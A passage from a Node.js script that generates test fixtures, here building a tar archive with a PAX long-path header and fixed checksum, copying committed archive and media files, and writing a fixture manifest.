      let len = Buffer.byteLength(body) + 2;
      while (String(len).length + Buffer.byteLength(body) !== len) len = String(len).length + Buffer.byteLength(body);
      return `${len}${body}`;
    };
    const pax = Buffer.from(record('path', long));
    const paxTar = tar([['PaxHeader/long', pax]]);
    // Patch the first header's typeflag to 'x' and fix its checksum; then append the real file.
    paxTar[156] = 0x78;
    paxTar.write('        ', 148);
    let sum = 0;
    for (let i = 0; i < 512; i++) sum += paxTar[i];
    paxTar.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    const body = tar([['placeholder.txt', Buffer.from('long path\n')]]);
    await put('archive/pax-long.tar', Buffer.concat([paxTar.subarray(0, paxTar.length - 1024), body]), { path: long });
  }
  // Committed fixtures that cannot be produced in CI (see static/ATTRIBUTION.md).
  for (const dir of ['archive', 'media']) {
    for (const name of await readdir(join(staticRoot, dir))) {
      await put(`${dir}/${name}`, await readFile(join(staticRoot, dir, name)), { static: true });
    }
  }
}

await images();
await pdfs();
await qr();
await data();
await office();
await text();
await fonts();
await archives();
await writeFile(join(root, 'manifest.json'), JSON.stringify(manifest, null, 2) + '\n');
console.log(`Generated ${Object.keys(manifest).length} fixtures in ${root}`);
